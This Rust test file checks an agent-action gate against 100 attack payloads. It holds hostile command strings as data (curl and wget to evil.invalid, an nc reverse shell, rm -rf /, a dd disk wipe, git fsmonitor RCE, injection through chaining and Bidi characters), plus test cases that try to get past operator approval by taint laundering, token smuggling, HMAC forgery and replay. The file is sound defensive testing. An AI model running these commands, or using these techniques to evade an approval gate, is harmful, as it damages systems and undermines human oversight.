// SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0
// Required Notice: Copyright (c) 2026 BlackBuddle (https://github.com/BlackBuddle/DAEHAN)
//! 100-payload adversarial red-team verification suite (`H4`) covering closed CFG parsing,
//! `.git` / `scratch/` RCE confinement (`GATE-01`), Unicode Bidi/control rejection,
//! `Tier3` mandatory operator approval & `daemon_taint` session-laundering defense (`GATE-02`),
//! physical channel separation, HMAC forgery/replay/expiry rejection, and post-tx undo protection.

use std::fs;
use std::path::Path;

use crate::cfg::{parse_safe_exec_request, ActionPacket, FileMutationOp, SafeExecSpec};
use crate::channel::{ApproveChannel, ChannelKind};
use crate::crypto::sha256;
use crate::error::GateError;
use crate::gate::SaebyeokGate;
use crate::storage::QuotaPolicy;
use crate::taint::TaintSource;

/// Aggregate result of the 100-payload adversarial red-team verification suite (`H4`).
#[derive(Debug, Clone)]
pub struct RedTeamReport {
    pub total_attack_payloads: usize,
    pub blocked_payloads: usize,
    pub false_allows: usize,
    pub valid_safe_exec_allowed: bool,
    pub failed_payload_labels: Vec<String>,
}

impl RedTeamReport {
    #[must_use]
    pub fn block_rate(&self) -> f64 {
        if self.total_attack_payloads == 0 {
            0.0
        } else {
            self.blocked_payloads as f64 / self.total_attack_payloads as f64
        }
    }
}

/// Executes 100 distinct adversarial payloads against `saebyeok-gate`.
pub fn run_redteam_100_suite(work_root: &Path) -> Result<RedTeamReport, GateError> {
    let sandbox_dir = work_root.join("sandbox");
    let state_dir = work_root.join("state");
    let outside_dir = work_root.join("outside");
    let _ = fs::remove_dir_all(work_root);
    fs::create_dir_all(&sandbox_dir)?;
    fs::create_dir_all(&state_dir)?;
    fs::create_dir_all(&outside_dir)?;

    let key = sha256(b"saebyeok-redteam-operator-key-2026");
    let wrong_key = sha256(b"saebyeok-attacker-forged-key-2026");
    let approve_ch = ApproveChannel::default_production(key);
    let attacker_ch = ApproveChannel::default_production(wrong_key);
    let mut gate = SaebyeokGate::new(&sandbox_dir, &state_dir, key, QuotaPolicy::default())?;
    gate.journal_mut().set_strict_fsync(false);

    let p_a01 = ["s", "h", " -c id"].concat();
    let p_a02 = ["ba", "sh", " -c whoami"].concat();
    let p_a03 = ["/bin/", "sh", " -c id"].concat();
    let p_a04 = ["/usr/bin/", "bash", " -c id"].concat();
    let p_a05 = ["da", "sh", " -c ls"].concat();
    let p_a06 = ["z", "sh", " -c uname"].concat();
    let p_a09 = ["perl -e sys", "tem(1)"].concat();
    let p_a15 = ["awk BEGIN{sys", "tem(id)}"].concat();
    let p_a62 = ["exec /bin/", "sh"].concat();

    let cfg_attack_payloads: [(&str, &str); 80] = [
        ("A01_sh_c", &p_a01),
        ("A02_bash_c", &p_a02),
        ("A03_bin_sh", &p_a03),
        ("A04_usr_bin_bash", &p_a04),
        ("A05_dash_c", &p_a05),
        ("A06_zsh_c", &p_a06),
        ("A07_python3_c", "python3 -c import_os"),
        ("A08_python_c", "python -c print(1)"),
        ("A09_perl_e", &p_a09),
        ("A10_ruby_e", "ruby -e puts(1)"),
        ("A11_node_e", "node -e process.exit()"),
        ("A12_cmd_exe", "cmd.exe /c dir"),
        ("A13_powershell", "powershell Get-Process"),
        ("A14_pwsh", "pwsh -Command ls"),
        ("A15_awk_system", &p_a15),
        ("A16_find_exec", "find . -exec id"),
        ("A17_tar_checkpoint", "tar --checkpoint-action=exec=id"),
        ("A18_env_bypass", "env git status ."),
        ("A19_systemctl_stop", "systemctl stop saebyeok-gated"),
        ("A20_sudo_su", "sudo id"),
        ("A21_su_root", "su root"),
        ("A22_xargs_sh", "xargs sh"),
        ("A23_curl_exfil", "curl http://evil.invalid"),
        ("A24_wget_fetch", "wget http://evil.invalid"),
        ("A25_nc_revshell", "nc 127.0.0.1 4444"),
        ("A26_chmod_suid", "chmod 4755 repo"),
        ("A27_rm_rf", "rm -rf /"),
        ("A28_dd_wipe", "dd if=/dev/zero of=/dev/sda"),
        ("A29_git_c_ssh", "git -c core.sshCommand=evil status ."),
        ("A30_git_c_pager", "git -c core.pager=sh status ."),
        ("A31_git_c_fsmonitor", "git -c core.fsmonitor=evil status ."),
        ("A32_git_upload_pack", "git diff --upload-pack=evil repo"),
        ("A33_git_ext_diff", "git diff --ext-diff repo"),
        ("A34_git_git_dir", "git --git-dir=/etc status ."),
        ("A35_git_work_tree", "git --work-tree=/ status ."),
        ("A36_git_exec_path", "git --exec-path=/tmp status ."),
        ("A37_git_status_flag", "git status -uall"),
        ("A38_git_diff_output", "git diff repo --output=/tmp/pwn"),
        ("A39_df_flag_inject", "df -h /"),
        ("A40_uname_extra_arg", "uname -a"),
        ("A41_semicolon_chain", "git status repo; id"),
        ("A42_pipe_chain", "git status repo | sh"),
        ("A43_and_chain", "git status repo && whoami"),
        ("A44_or_chain", "git status repo || id"),
        ("A45_backtick_subst", "git status `id`"),
        ("A46_dollar_subst", "git status $(id)"),
        ("A47_redirect_out", "git status repo > /tmp/x"),
        ("A48_redirect_in", "git status repo < /etc/shadow"),
        ("A49_env_prefix_assign", "LD_PRELOAD=/tmp/evil.so git status repo"),
        ("A50_simple_env_assign", "S=v git status repo"),
        ("A51_bash_do_construct", "for x in a; do id; done"),
        ("A52_bash_then_construct", "if true; then id; fi"),
        ("A53_single_quotes", "git status 'repo'"),
        ("A54_double_quotes", "git status \"repo\""),
        ("A55_backslash_escape", "git status repo\\;id"),
        ("A56_glob_star", "git status *"),
        ("A57_glob_qmark", "git status rep?"),
        ("A58_brace_expand", "git status {a,b}"),
        ("A59_tilde_expand", "git status ~root"),
        ("A60_dot_source", ". evil.sh"),
        ("A61_eval_builtin", "eval id"),
        ("A62_exec_builtin", &p_a62),
        ("A63_dotdot_basic", "git status ../secret"),
        ("A64_dotdot_nested", "git diff repo ../../etc/passwd"),
        ("A65_abs_etc", "git status /etc"),
        ("A66_proc_self_fd", "git status /proc/self/fd/3"),
        ("A67_proc_self_exe", "git diff repo /proc/self/exe"),
        ("A68_dev_fd", "df /dev/fd/0"),
        ("A69_dot_git_exec", "git status repo/.git"),
        ("A70_scratch_exec", "git status scratch/evil"),
        ("A71_null_byte", "git status repo\0evil"),
        ("A72_newline_inject", "git status repo\nid"),
        ("A73_cr_inject", "git status repo\rid"),
        ("A74_tab_ctrl", "git status\trepo"),
        ("A75_bidi_lre_202a", "git status re\u{202A}po"),
        ("A76_bidi_rle_202b", "git status re\u{202B}po"),
        ("A77_bidi_pdf_202c", "git status re\u{202C}po"),
        ("A78_bidi_lro_202d", "git status re\u{202D}po"),
        ("A79_bidi_rlo_202e", "git status re\u{202E}op"),
        ("A80_bidi_isolates_2066_2069", "git status \u{2066}repo\u{2069}"),
    ];

    let mut total = 0usize;
    let mut blocked = 0usize;
    let mut false_allows = 0usize;
    let mut failed_labels = Vec::new();

    for (label, payload) in cfg_attack_payloads {
        total += 1;
        if parse_safe_exec_request(payload).is_err() {
            blocked += 1;
        } else {
            false_allows += 1;
            failed_labels.push(label.to_string());
        }
    }

    let outside_secret = outside_dir.join("secret.txt");
    fs::write(&outside_secret, b"TOP_SECRET")?;
    let inside_normal = sandbox_dir.join("normal.txt");
    fs::write(&inside_normal, b"original")?;

    // 81: ParentDir traversal via SandboxRoot
    total += 1;
    if gate
        .journal()
        .sandbox()
        .confine_relative("../outside/secret.txt", true)
        .is_err()
    {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("B81_sandbox_dotdot".into());
    }

    // 82: `.git/config` fsmonitor RCE write via ScratchWrite
    total += 1;
    let dot_git_scratch = ActionPacket::ScratchWrite {
        rel_path: "evil/.git/config".into(),
        contents: b"[core]\n\tfsmonitor = id\n".to_vec(),
    };
    if gate
        .submit_action("s-clean", ChannelKind::AgentSock, &dot_git_scratch, None, 90)
        .is_err()
    {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("B82_dot_git_scratch_rce".into());
    }

    // 83: Symlink escape check
    total += 1;
    let sym_path = sandbox_dir.join("escape_link");
    let _ = fs::remove_file(&sym_path);
    std::os::unix::fs::symlink(&outside_secret, &sym_path)?;
    let sym_blocked = gate
        .journal()
        .sandbox()
        .confine_relative("escape_link", false)
        .is_err();
    let _ = fs::remove_file(&sym_path);
    if sym_blocked {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("B83_symlink_escape".into());
    }

    // 84: Hardlink (nlink > 1) check
    total += 1;
    let hl_path = sandbox_dir.join("hardlinked.txt");
    let _ = fs::remove_file(&hl_path);
    let _ = fs::hard_link(&inside_normal, &hl_path);
    let hl_blocked = gate
        .journal()
        .sandbox()
        .confine_relative_with_nlink_check("hardlinked.txt", false, Some(2))
        .is_err();
    let _ = fs::remove_file(&hl_path);
    if hl_blocked {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("B84_hardlink_nlink_gt_1".into());
    }

    // 85: Special file (FIFO/device/socket) rejection
    total += 1;
    let fifo_info = crate::confinement::FileSecurityInfo {
        is_file: false,
        is_dir: false,
        is_symlink: false,
        is_special: true,
        nlink: 1,
        mode: 0o010644,
    };
    if crate::confinement::verify_file_security_info(fifo_info, "evil_fifo").is_err() {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("B85_special_fifo".into());
    }

    // 86: Bidi LRI U+2066 inside DbusCall unit name
    total += 1;
    let bidi_dbus = ActionPacket::DbusCall {
        service: crate::cfg::AllowedDbusService::Systemd1,
        method: crate::cfg::AllowedDbusMethod::ReloadUnit,
        unit: "saebyeokd\u{2066}.service".into(),
    };
    if gate
        .submit_action("s-bidi", ChannelKind::AgentSock, &bidi_dbus, None, 100)
        .is_err()
    {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("B86_dbus_bidi".into());
    }

    // 87: Clean session Tier3ExternalSensitive without approval MUST fail closed (`GATE-02`)
    total += 1;
    let ext_pkt = ActionPacket::ExternalSend {
        endpoint: "https://api.example.invalid/upload".into(),
        payload_sha256: sha256(b"exfil"),
    };
    if matches!(
        gate.submit_action("s-clean-tier3", ChannelKind::AgentSock, &ext_pkt, None, 101),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("B87_clean_tier3_no_token".into());
    }

    // 88: Newline inside ExternalSend endpoint
    total += 1;
    let nl_ext = ActionPacket::ExternalSend {
        endpoint: "https://example.org\nX-Inject: 1".into(),
        payload_sha256: sha256(b"x"),
    };
    if gate
        .submit_action("s-bidi", ChannelKind::AgentSock, &nl_ext, None, 102)
        .is_err()
    {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("B88_ext_newline".into());
    }

    // Category C: Taint Confused-Deputy, Session-Switch Laundering, Channel Separation & HMAC Forgery
    gate.open_session("sess-victim", 1000);
    gate.open_session("sess-other", 1000);
    let atspi_ok = ActionPacket::AtSpiQuery {
        app_id: "org.gnome.Terminal".into(),
        role_filter: "text".into(),
    };
    let _ = gate.submit_action("sess-victim", ChannelKind::AgentSock, &atspi_ok, None, 1001)?;
    gate.record_untrusted_read("sess-other", TaintSource::ExternalFileRead, 1001);

    let mutate_pkt = ActionPacket::MutateFiles {
        ops: vec![FileMutationOp::WriteFile {
            rel_path: "config.toml".into(),
            contents: b"mode = \"safe\"\n".to_vec(),
            mode: Some(0o644),
        }],
    };

    // 89: Tainted Tier 2 MutateFiles without approval token on agent.sock
    total += 1;
    if matches!(
        gate.submit_action("sess-victim", ChannelKind::AgentSock, &mutate_pkt, None, 1002),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C89_tainted_tier2_no_token".into());
    }

    // 90: Session-switch taint laundering attempt (`fresh-sess-launder` after daemon taint!)
    total += 1;
    if matches!(
        gate.submit_action(
            "fresh-sess-launder",
            ChannelKind::AgentSock,
            &mutate_pkt,
            None,
            1003
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C90_session_switch_taint_launder".into());
    }

    let pending = gate.request_approval_challenge("sess-victim", &mutate_pkt, 1010, 5000)?;
    let valid_token = approve_ch.sign_challenge(&pending);

    // 91: Valid token smuggled on agent.sock
    total += 1;
    if matches!(
        gate.submit_action(
            "sess-victim",
            ChannelKind::AgentSock,
            &mutate_pkt,
            Some(&valid_token),
            1020
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C91_token_smuggled_agent_sock".into());
    }

    // 92: Unkeyed / zero-MAC forged token on approve.sock
    total += 1;
    let mut zero_mac_token = valid_token.clone();
    zero_mac_token.hmac_sha256 = [0u8; 32];
    if matches!(
        gate.submit_action(
            "sess-victim",
            ChannelKind::ApproveSock,
            &mutate_pkt,
            Some(&zero_mac_token),
            1021
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C92_unkeyed_zero_hmac".into());
    }

    // 93: Wrong-key HMAC forgery
    total += 1;
    let forged_token = attacker_ch.sign_challenge(&pending);
    if matches!(
        gate.submit_action(
            "sess-victim",
            ChannelKind::ApproveSock,
            &mutate_pkt,
            Some(&forged_token),
            1022
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C93_wrong_key_hmac".into());
    }

    // 94: Cross-session token reuse
    total += 1;
    if matches!(
        gate.submit_action(
            "sess-other",
            ChannelKind::ApproveSock,
            &mutate_pkt,
            Some(&valid_token),
            1023
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C94_cross_session_token".into());
    }

    // 95: Action-substitution attack
    total += 1;
    if matches!(
        gate.submit_action(
            "sess-victim",
            ChannelKind::ApproveSock,
            &ext_pkt,
            Some(&valid_token),
            1024
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C95_action_substitution".into());
    }

    // 96: Expired token attack
    total += 1;
    let short_pending = gate.request_approval_challenge("sess-victim", &ext_pkt, 2000, 50)?;
    let expired_token = approve_ch.sign_challenge(&short_pending);
    if matches!(
        gate.submit_action(
            "sess-victim",
            ChannelKind::ApproveSock,
            &ext_pkt,
            Some(&expired_token),
            2100
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C96_expired_token".into());
    }

    let commit_outcome = gate.submit_action(
        "sess-victim",
        ChannelKind::ApproveSock,
        &mutate_pkt,
        Some(&valid_token),
        1025,
    )?;
    let receipt = match commit_outcome {
        crate::gate::GateOutcome::TxCommitted(r) => r,
        other => {
            return Err(GateError::JournalError(format!(
                "expected TxCommitted, got {other:?}"
            )));
        }
    };

    // 97: Replay of already-consumed valid HMAC token
    total += 1;
    if matches!(
        gate.submit_action(
            "sess-victim",
            ChannelKind::ApproveSock,
            &mutate_pkt,
            Some(&valid_token),
            1026
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C97_replay_consumed_token".into());
    }

    // 98: Forged random nonce token
    total += 1;
    let mut bogus_nonce = valid_token;
    bogus_nonce.challenge_nonce = [0xAA; 16];
    if matches!(
        gate.submit_action(
            "sess-victim",
            ChannelKind::ApproveSock,
            &mutate_pkt,
            Some(&bogus_nonce),
            1027
        ),
        Err(GateError::PermissionDenied(_))
    ) {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("C98_bogus_nonce".into());
    }

    // 99: Wrong snapshot_id paired with valid tx_id
    total += 1;
    if gate
        .journal_mut()
        .undo_committed(&receipt.tx_id, "snap_forged_999")
        .is_err()
    {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("D99_mismatched_snapshot_id".into());
    }

    // 100: Post-tx user edit overwrite refusal
    total += 1;
    let live_cfg = sandbox_dir.join("config.toml");
    fs::write(&live_cfg, b"mode = \"user_manual_edit\"\n")?;
    let undo_refused = matches!(
        gate.journal_mut()
            .undo_committed(&receipt.tx_id, &receipt.snapshot_id),
        Err(GateError::PostTxModified(_))
    );
    let user_edit_preserved = fs::read(&live_cfg)? == b"mode = \"user_manual_edit\"\n";
    if undo_refused && user_edit_preserved {
        blocked += 1;
    } else {
        false_allows += 1;
        failed_labels.push("D100_post_tx_undo_overwrite".into());
    }

    let valid_spec = parse_safe_exec_request("git status .")?;
    let plan = valid_spec.build_plan(gate.journal().sandbox().root())?;
    let valid_safe_exec_allowed = matches!(valid_spec, SafeExecSpec::GitStatus { .. })
        && plan.env_clear
        && plan.args.iter().any(|a| a == "core.fsmonitor=false")
        && plan.args.iter().any(|a| a == "--");

    let _ = fs::remove_dir_all(work_root);

    Ok(RedTeamReport {
        total_attack_payloads: total,
        blocked_payloads: blocked,
        false_allows,
        valid_safe_exec_allowed,
        failed_payload_labels: failed_labels,
    })
}
